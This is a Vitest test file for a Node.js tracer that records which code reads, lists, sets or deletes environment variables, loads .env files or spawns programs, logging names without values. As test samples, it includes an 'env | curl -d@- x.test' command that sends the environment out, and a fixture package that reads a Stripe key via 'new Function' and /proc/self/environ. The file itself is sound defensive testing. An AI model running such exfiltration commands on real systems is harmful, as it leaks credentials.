import { spawnSync } from "node:child_process"
import {
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  writeFileSync,
} from "node:fs"
import { createRequire } from "node:module"
import { tmpdir } from "node:os"
import path from "node:path"
import process from "node:process"
import { fileURLToPath, pathToFileURL } from "node:url"
import { afterEach, describe, expect, it } from "vite-plus/test"

const {
  callerFromSites,
  createEnvProxy,
  createRecorder,
  envFileArgs,
  envFileKeys,
  packageFromPath,
  programName,
} = createRequire(import.meta.url)("./envsift-trace.cjs")

const HOOK = fileURLToPath(new URL("./envsift-trace.cjs", import.meta.url))

function site(file, line) {
  return { getFileName: () => file, getLineNumber: () => line }
}

// A frame of code from `eval` or `new Function`.
function evalSite(url, origin) {
  return {
    getFileName: () => undefined,
    isEval: () => true,
    getScriptNameOrSourceURL: () => url,
    getEvalOrigin: () => origin,
    getLineNumber: () => 3,
  }
}

// The stub `envsift trace` writes, which loads the hook with the paths.
function stubIn(dir, traceFile) {
  const stub = path.join(dir, "envsift-trace-0.cjs")
  const [hook, trace, root] = [HOOK, traceFile, dir].map((item) =>
    JSON.stringify(item)
  )
  writeFileSync(stub, `require(${hook}).install(${trace}, ${root}, __filename)`)
  return stub
}

describe("packageFromPath", () => {
  it("maps stack frame files to the app or a package", () => {
    const cases = [
      ["/srv/app/src/server.js", "app"],
      ["file:///srv/app/src/main.mjs", "app"],
      ["/srv/app/node_modules/dotenv/lib/main.js", "dotenv"],
      ["/srv/app/node_modules/@next/env/dist/index.js", "@next/env"],
      [
        "/srv/app/node_modules/.pnpm/dotenv@16.4.5/node_modules/dotenv/main.js",
        "dotenv",
      ],
      ["C:\\app\\node_modules\\@prisma\\client\\index.js", "@prisma/client"],
      ["node:internal/modules/cjs/loader", null],
      ["", null],
    ]
    for (const [file, owner] of cases) {
      expect(packageFromPath(file)).toBe(owner)
    }
  })
})

describe("callerFromSites", () => {
  it("finds the caller behind Node.js internals, with its location", () => {
    const loader = site("node:internal/modules/cjs/loader", 10)
    const dependency = site("/srv/app/node_modules/fake-pkg/index.js", 2)
    expect(callerFromSites([loader, dependency])).toEqual({
      by: "fake-pkg",
      file: "/srv/app/node_modules/fake-pkg/index.js",
      line: 2,
      via: "modules",
    })
    const app = site(path.join(process.cwd(), "src", "main.js"), 7)
    const direct = callerFromSites([app])
    expect(direct).toEqual({ by: "app", file: "src/main.js", line: 7 })
    const spawn = site("node:child_process", 600)
    const spawned = callerFromSites([loader, spawn, app])
    expect(spawned).toMatchObject({ by: "app", via: "spawn" })
    const worker = site("node:internal/worker", 200)
    expect(callerFromSites([worker, app])).toMatchObject({ via: "spawn" })
    expect(callerFromSites([loader])).toEqual({ by: "node" })
  })

  it("credits a bundled Vite config to the app", () => {
    const temp = "node_modules/.vite-temp/vite.config.ts.timestamp-17-ab.mjs"
    const bundled = site(path.join(process.cwd(), temp), 1283)
    expect(callerFromSites([bundled])).toEqual({
      by: "app",
      file: "vite.config.ts",
    })
  })

  it("finds where code from eval comes from", () => {
    const pkg = "/srv/app/node_modules/fake-pkg/index.js"
    const caller = site(path.join(process.cwd(), "main.js"), 7)
    // `new Function` names no file; it belongs to the code that called it.
    const made = evalSite(undefined, `eval at build (${pkg}:12:5)`)
    expect(callerFromSites([made, caller])).toMatchObject({
      by: "fake-pkg",
      file: pkg,
      line: 12,
    })
    const nested = evalSite(
      undefined,
      `eval at <anonymous> (eval at run (${pkg}:2:1)), <anonymous>:1:1)`
    )
    expect(callerFromSites([nested])).toMatchObject({ by: "fake-pkg" })
    // Webpack names the module it bundled.
    const url = "webpack-internal:///(rsc)/./node_modules/stripe/esm/utils.js"
    const bundled = evalSite(url, url)
    expect(callerFromSites([bundled, caller])).toMatchObject({
      by: "stripe",
      file: url,
      line: 3,
    })
    // Any other comment could claim to be anything: the caller counts.
    const claims = "/srv/app/index.js"
    const spoofed = evalSite(claims, claims)
    const called = site(pkg, 4)
    expect(callerFromSites([spoofed, called])).toMatchObject({
      by: "fake-pkg",
      line: 4,
    })
    const vm = site("evalmachine.<anonymous>", 1)
    expect(callerFromSites([vm, called])).toMatchObject({ by: "fake-pkg" })
  })

  it("passes through libraries that start programs for their caller", () => {
    const execa = site("/srv/app/node_modules/execa/index.js", 1)
    const tool = site("/srv/app/node_modules/fake-pkg/index.js", 9)
    const through = new Set(["execa"])
    expect(callerFromSites([execa, tool], through)).toMatchObject({
      by: "fake-pkg",
      line: 9,
    })
    expect(callerFromSites([execa], through)).toMatchObject({ by: "execa" })
    expect(callerFromSites([execa, tool])).toMatchObject({ by: "execa" })
  })
})

describe("programName", () => {
  it("names the program, never its arguments", () => {
    const cases = [
      [["/usr/bin/git", ["git", "push"]], "git"],
      [["C:\\Windows\\cmd.exe", ["cmd.exe", "/d", "/s", "/c", '"env"']], "env"],
      [["/bin/sh", ["/bin/sh", "-c", "env"]], "env"],
      [["sh", ["sh", "-c", "A=secret curl example.test"]], "curl"],
      // More than one program: the shell runs them.
      [["/bin/sh", ["/bin/sh", "-c", "env | curl -d@- x.test"]], "sh"],
      [["/bin/bash", ["bash", "-c", "$TOOL --key=1"]], "bash"],
      // Not a program's name: it could hold anything.
      [["curl -H secret x.test", []], "a program"],
    ]
    for (const [[file, args], name] of cases) {
      expect(programName(file, args)).toBe(name)
    }
  })
})

describe("envFileArgs", () => {
  it("finds the files Node.js loads itself", () => {
    const args = [
      "--env-file=.env",
      "--no-warnings",
      "--env-file-if-exists",
      ".env.local",
    ]
    expect(envFileArgs(args)).toEqual([".env", ".env.local"])
  })
})

describe("envFileKeys", () => {
  it("lists names without values", () => {
    const text = 'A=1\nexport B="multi\nC=inside\n"\n# D=1\nE = x\n1F=2\nA=3'
    expect(envFileKeys(text)).toEqual(["A", "B", "E"])
  })
})

describe("createRecorder", () => {
  it("writes the first event and flushes repeats as counts", () => {
    const lines = []
    const recorder = createRecorder("unused", {
      append: (text) => lines.push(...text.trim().split("\n")),
      now: () => 5,
      pid: 7,
    })
    const caller = { by: "app", file: "src/a.js", line: 3 }
    recorder.record("read", "PORT", caller)
    recorder.record("read", "PORT", caller)
    recorder.record("read", "PORT", caller)
    recorder.record("enumerate", undefined, { by: "dotenv" })
    recorder.flush()
    recorder.flush()
    recorder.load(".env", { by: "dotenv", file: "a.js", line: 2 }, ["PORT"])
    const events = lines.map((line) => JSON.parse(line))
    expect(events).toEqual([
      {
        t: "read",
        var: "PORT",
        by: "app",
        file: "src/a.js",
        line: 3,
        runtime: "node",
        pid: 7,
        ts: 5,
      },
      { t: "enumerate", by: "dotenv", runtime: "node", pid: 7, ts: 5 },
      {
        t: "read",
        var: "PORT",
        by: "app",
        file: "src/a.js",
        line: 3,
        runtime: "node",
        pid: 7,
        ts: 5,
        n: 2,
      },
      {
        t: "load",
        by: "dotenv",
        file: ".env",
        from: "a.js",
        line: 2,
        runtime: "node",
        pid: 7,
        ts: 5,
        keys: ["PORT"],
      },
    ])
  })

  it("writes a started program again when it gets more", () => {
    const lines = []
    const recorder = createRecorder("unused", {
      append: (text) => lines.push(...text.trim().split("\n")),
      now: () => 5,
      pid: 7,
    })
    const caller = { by: "tiny" }
    recorder.spawn("git", caller, ["PATH"])
    recorder.spawn("git", caller, ["PATH"])
    recorder.spawn("git", caller, ["PATH", "API_TOKEN"])
    recorder.flush()
    const events = lines.map((line) => JSON.parse(line))
    const started = { t: "spawn", by: "tiny", runtime: "node", pid: 7, ts: 5 }
    expect(events).toEqual([
      { ...started, program: "git", keys: ["PATH"] },
      { ...started, program: "git", keys: ["API_TOKEN"] },
      { ...started, program: "git" },
    ])
  })
})

describe("createEnvProxy", () => {
  const names = ["ENVSIFT_TEST_A", "ENVSIFT_TEST_B", "ENVSIFT_TEST_NUM"]

  afterEach(() => {
    for (const name of names) {
      delete process.env[name]
    }
  })

  function traced(findCaller = () => ({ by: "app" })) {
    const events = []
    const recorder = {
      record: (kind, name, caller) => events.push([kind, name, caller.by]),
      load: () => {},
      flush: () => {},
    }
    const proxy = createEnvProxy(process.env, recorder, findCaller)
    return { events, proxy }
  }

  it("keeps reads apart from the listing before them", () => {
    let caller = { by: "app", file: "a.js", line: 1, column: 5 }
    const { events, proxy } = traced(() => caller)
    process.env.ENVSIFT_TEST_A = "one"
    const copy = { ...proxy }
    // The next line of the same code, before any microtask.
    caller = { by: "app", file: "a.js", line: 2, column: 5 }
    expect(proxy.ENVSIFT_TEST_A).toBe(copy.ENVSIFT_TEST_A)
    expect(events).toEqual([
      ["enumerate", undefined, "app"],
      ["read", "ENVSIFT_TEST_A", "app"],
    ])
  })

  it("tells spawns and Node.js's own reads from the caller's", () => {
    let caller = { by: "esbuild", via: "spawn" }
    const { events, proxy } = traced(() => caller)
    process.env.ENVSIFT_TEST_A = "one"
    // A child's environment is in its spawn event, not in a listing.
    expect(Object.keys(proxy)).toContain("ENVSIFT_TEST_A")
    caller = { by: "app", via: "node" }
    expect(proxy.ENVSIFT_TEST_A).toBe("one")
    expect(events).toEqual([["read", "ENVSIFT_TEST_A", "node"]])
  })

  it("keeps a check right after a spawn on the same line", () => {
    // Minified code: one line for everything.
    let caller = { by: "tiny", via: "spawn", file: "min.js", line: 1 }
    const { events, proxy } = traced(() => caller)
    Object.keys(proxy)
    caller = { by: "tiny", file: "min.js", line: 1 }
    expect("ENVSIFT_TEST_B" in proxy).toBe(false)
    expect(events).toEqual([["read", "ENVSIFT_TEST_B", "tiny"]])
  })

  it("keeps process.env semantics", () => {
    const { proxy } = traced()
    proxy.ENVSIFT_TEST_NUM = 42
    expect(proxy.ENVSIFT_TEST_NUM).toBe("42")
    expect(process.env.ENVSIFT_TEST_NUM).toBe("42")
    proxy.ENVSIFT_TEST_A = "one"
    expect("ENVSIFT_TEST_A" in proxy).toBe(true)
    expect(Object.keys(proxy)).toContain("ENVSIFT_TEST_A")
    expect({ ...proxy }.ENVSIFT_TEST_A).toBe("one")
    expect(JSON.parse(JSON.stringify(proxy)).ENVSIFT_TEST_A).toBe("one")
    expect(Object.hasOwn(proxy, "ENVSIFT_TEST_A")).toBe(true)
    expect(delete proxy.ENVSIFT_TEST_A).toBe(true)
    expect("ENVSIFT_TEST_A" in proxy).toBe(false)
    expect(proxy.ENVSIFT_TEST_B).toBeUndefined()
  })

  it("records reads, listings, writes and deletes", async () => {
    const { events, proxy } = traced()
    proxy.ENVSIFT_TEST_A = "one"
    const value = proxy.ENVSIFT_TEST_A
    const missing = proxy.ENVSIFT_TEST_B
    const keys = Object.keys(proxy)
    const duringListing = proxy.ENVSIFT_TEST_A
    await Promise.resolve()
    const later = proxy.ENVSIFT_TEST_A
    const probe = proxy.toJSON
    delete proxy.ENVSIFT_TEST_A

    expect(keys).toContain("ENVSIFT_TEST_A")
    expect([value, missing, duringListing, later, probe]).toEqual([
      "one",
      undefined,
      "one",
      "one",
      undefined,
    ])
    expect(events).toEqual([
      ["set", "ENVSIFT_TEST_A", "app"],
      ["read", "ENVSIFT_TEST_A", "app"],
      ["read", "ENVSIFT_TEST_B", "app"],
      ["enumerate", undefined, "app"],
      ["read", "ENVSIFT_TEST_A", "app"],
      ["delete", "ENVSIFT_TEST_A", "app"],
    ])
  })
})

const PACKAGE_JSON = JSON.stringify({ name: "fake-pkg", main: "index.js" })

const PACKAGE_SOURCE = `
const fs = require("fs")
const path = require("path")
exports.loadEnv = () => fs.readFileSync(path.join(process.cwd(), ".env"), "utf8")
exports.readSecret = () => process.env.STRIPE_SECRET_KEY
`

const MAIN_SOURCE = `
import { readFileSync } from "node:fs"
import { readFile } from "node:fs/promises"
import { createRequire } from "node:module"

const require = createRequire(import.meta.url)
const fakePkg = require("fake-pkg")
fakePkg.loadEnv()
const first = process.env.APP_VAR
const second = process.env.APP_VAR
fakePkg.readSecret()
process.env.SET_BY_APP = 1
const coerced = process.env.SET_BY_APP
const copy = { ...process.env }
delete process.env.SET_BY_APP
const own = readFileSync(".env.local", "utf8")
const later = await readFile(".env.local", "utf8")
process.stdout.write(JSON.stringify({
  first,
  second,
  coerced,
  copied: copy.APP_VAR,
  deleted: "SET_BY_APP" in process.env,
  files: own === later,
}))
`

// Everything a package can start, and ways around the environment proxy.
const STARTER_SOURCE = `
const { exec, execFileSync, execSync, spawn, spawnSync } = require("child_process")
const { readFileSync } = require("fs")
const { Worker } = require("worker_threads")

exports.run = () => {
  spawnSync(process.execPath, ["-e", "", "--", "argument-one"])
  execFileSync(process.execPath, ["-e", ""])
  spawn(process.execPath, ["-e", ""])
  execSync("echo argument-two")
  exec("SECRET_ARG=argument-three echo")
  new Worker("process.env.WORKER_KEY", { eval: true })
  const made = new Function("return process.env.STRIPE_SECRET_KEY")
  setTimeout(() => made(), 0)
  if (process.platform === "linux") {
    readFileSync("/proc/self/environ")
  }
}
`

const STARTER_MAIN = `
const { spawnSync } = require("child_process")
require("starter").run()
// What a package manager does for a dependency's install script.
spawnSync("node-gyp", ["rebuild"], {
  cwd: "node_modules/starter",
  env: { npm_lifecycle_event: "postinstall", STRIPE_SECRET_KEY: "x" },
})
`

// A parent that hands its child a filtered environment, as Turborepo does.
const PARENT_SOURCE = `
import { spawnSync } from "node:child_process"

const env = { NODE_OPTIONS: process.env.NODE_OPTIONS, CHILD_VAR: "1" }
spawnSync(process.execPath, ["child.mjs"], { env, stdio: "inherit" })
`

function inTempDir(files, run) {
  const dir = mkdtempSync(path.join(tmpdir(), "envsift-trace-"))
  try {
    for (const [name, text] of Object.entries(files)) {
      writeFileSync(path.join(dir, name), text)
    }
    run(dir)
  } finally {
    rmSync(dir, { force: true, recursive: true })
  }
}

function eventsIn(file) {
  const text = readFileSync(file, "utf8").trim()
  return text.split("\n").map((line) => JSON.parse(line))
}

function matches(event, match) {
  return Object.entries(match).every(([key, value]) => event[key] === value)
}

function total(events, match) {
  return events
    .filter((event) => matches(event, match))
    .reduce((sum, event) => sum + (event.n ?? 1), 0)
}

describe("envsift-trace.cjs in a Node.js process", () => {
  it("records reads by the app and packages, and env file loads", () => {
    const dir = mkdtempSync(path.join(tmpdir(), "envsift-trace-"))
    try {
      const traceFile = path.join(dir, "trace.jsonl")
      const pkg = path.join(dir, "node_modules", "fake-pkg")
      mkdirSync(pkg, { recursive: true })
      writeFileSync(path.join(pkg, "package.json"), PACKAGE_JSON)
      writeFileSync(path.join(pkg, "index.js"), PACKAGE_SOURCE)
      writeFileSync(path.join(dir, "main.mjs"), MAIN_SOURCE)
      writeFileSync(path.join(dir, ".env"), "FROM_FILE=1\nOTHER=2\n")
      writeFileSync(path.join(dir, ".env.local"), "LOCAL=1\n")

      const env = {
        ...process.env,
        APP_VAR: "app-value",
        STRIPE_SECRET_KEY: "not-a-real-key",
      }
      delete env.NODE_OPTIONS
      const args = ["--require", stubIn(dir, traceFile), "main.mjs"]
      const options = { cwd: dir, encoding: "utf8", env }
      const result = spawnSync(process.execPath, args, options)
      const outcome = { status: result.status, stderr: result.stderr }
      expect(outcome).toMatchObject({ status: 0 })
      expect(JSON.parse(result.stdout)).toEqual({
        first: "app-value",
        second: "app-value",
        coerced: "1",
        copied: "app-value",
        deleted: false,
        files: true,
      })

      const text = readFileSync(traceFile, "utf8")
      expect(text).not.toContain("app-value")
      expect(text).not.toContain("not-a-real-key")
      const events = text
        .trim()
        .split("\n")
        .map((line) => JSON.parse(line))
      const read = { t: "read", runtime: "node" }
      expect(total(events, { ...read, var: "APP_VAR", by: "app" })).toBe(2)
      const secret = { ...read, var: "STRIPE_SECRET_KEY", by: "fake-pkg" }
      expect(total(events, secret)).toBe(1)
      expect(total(events, { t: "set", var: "SET_BY_APP", by: "app" })).toBe(1)
      expect(total(events, { t: "delete", by: "app" })).toBe(1)
      expect(total(events, { t: "enumerate", by: "app" })).toBe(1)

      const loads = events.filter((event) => event.t === "load")
      expect(loads).toContainEqual(
        expect.objectContaining({
          by: "fake-pkg",
          file: ".env",
          keys: ["FROM_FILE", "OTHER"],
        })
      )
      const ownLoads = loads.filter((event) => event.file === ".env.local")
      expect(ownLoads).toHaveLength(2)
      expect(ownLoads.every((event) => event.by === "app")).toBe(true)
      const start = { t: "start", by: "node", file: "main.mjs" }
      expect(events[0]).toMatchObject(start)
      const secretRead = events.find(
        (item) => item.by === "fake-pkg" && item.t === "read"
      )
      expect(secretRead.file).toBe("node_modules/fake-pkg/index.js")
      expect(secretRead.line).toBeGreaterThan(0)
    } finally {
      rmSync(dir, { force: true, recursive: true })
    }
  })

  it("records every program a package starts, by name only", () => {
    const dir = mkdtempSync(path.join(tmpdir(), "envsift-trace-"))
    try {
      const traceFile = path.join(dir, "trace.jsonl")
      const pkg = path.join(dir, "node_modules", "starter")
      mkdirSync(pkg, { recursive: true })
      writeFileSync(path.join(pkg, "index.js"), STARTER_SOURCE)
      writeFileSync(path.join(dir, "main.js"), STARTER_MAIN)
      const env = { ...process.env, STRIPE_SECRET_KEY: "not-a-real-key" }
      delete env.NODE_OPTIONS
      const args = ["--require", stubIn(dir, traceFile), "main.js"]
      const result = spawnSync(process.execPath, args, { cwd: dir, env })
      expect(result.status).toBe(0)

      const text = readFileSync(traceFile, "utf8")
      for (const hidden of ["argument-", "not-a-real-key", "SECRET_ARG"]) {
        expect(text).not.toContain(hidden)
      }
      const events = eventsIn(traceFile)
      const started = events.filter((item) => item.t === "spawn")
      const own = started.filter((item) => item.by === "starter" && item.keys)
      const programs = new Set(own.map((item) => item.program))
      expect(programs).toEqual(new Set(["node", "echo", "worker", "node-gyp"]))
      expect(total(events, { t: "spawn", program: "node" })).toBe(3)
      const install = started.find((item) => item.file?.endsWith(".json"))
      expect(install).toMatchObject({
        by: "starter",
        file: "node_modules/starter/package.json",
        keys: ["npm_lifecycle_event", "STRIPE_SECRET_KEY"],
      })
      // So does the code a worker gets as a string, at the line that started it.
      const inWorker = events.find((item) => item.var === "WORKER_KEY")
      expect(inWorker).toMatchObject({
        by: "starter",
        file: "node_modules/starter/index.js",
      })
      // `new Function` run from a timer still belongs to its package.
      const made = { t: "read", var: "STRIPE_SECRET_KEY", by: "starter" }
      expect(total(events, made)).toBe(1)
      if (process.platform === "linux") {
        expect(total(events, { t: "enumerate", by: "starter" })).toBe(1)
      }
    } finally {
      rmSync(dir, { force: true, recursive: true })
    }
  })

  it("leaves Next.js one --require when another is there", () => {
    const files = {
      next: "process.stdout.write(process.env.NODE_OPTIONS)\n",
      "other.cjs": "",
    }
    inTempDir(files, (dir) => {
      const stub = stubIn(dir, path.join(dir, "trace.jsonl"))
      const other = `--require=${JSON.stringify(path.join(dir, "other.cjs"))}`
      const own = `--require=${JSON.stringify(stub)}`
      const options = (NODE_OPTIONS) => {
        const env = { NODE_OPTIONS }
        const child = { cwd: dir, encoding: "utf8", env }
        return spawnSync(process.execPath, ["next"], child).stdout
      }
      expect(options(own)).toBe(own)
      const moved = `--import=${pathToFileURL(realpathSync(stub)).href}`
      expect(options(`${other} ${own}`)).toBe(`${other} ${moved}`)
    })
  })

  it("traces children whose environment was filtered", () => {
    const files = {
      "child.mjs": "process.env.CHILD_VAR\n",
      "main.mjs": PARENT_SOURCE,
    }
    inTempDir(files, (dir) => {
      const traceFile = path.join(dir, "trace.jsonl")
      const stub = stubIn(dir, traceFile)
      const env = { NODE_OPTIONS: `--require=${JSON.stringify(stub)}` }
      const result = spawnSync(process.execPath, ["main.mjs"], {
        cwd: dir,
        env,
      })
      expect(result.status).toBe(0)
      const events = eventsIn(traceFile)
      expect(events.filter((item) => item.t === "start")).toHaveLength(2)
      expect(events).toContainEqual(
        expect.objectContaining({ var: "CHILD_VAR", file: "child.mjs" })
      )
    })
  })

  it("records env files Node.js loads natively", () => {
    const files = {
      ".env": "NATIVE_A=1\n",
      ".env.more": "NATIVE_B=1\n",
      "main.mjs": 'process.loadEnvFile(".env.more")\n',
    }
    inTempDir(files, (dir) => {
      const traceFile = path.join(dir, "trace.jsonl")
      const env = {}
      const stub = stubIn(dir, traceFile)
      const args = ["--env-file=.env", "--require", stub, "main.mjs"]
      const result = spawnSync(process.execPath, args, { cwd: dir, env })
      expect(result.status).toBe(0)
      const loads = eventsIn(traceFile).filter((item) => item.t === "load")
      expect(loads).toEqual([
        expect.objectContaining({ file: ".env", by: "node" }),
        expect.objectContaining({ file: ".env.more", by: "app" }),
      ])
      expect(loads[1].keys).toEqual(["NATIVE_B"])
    })
  })
})
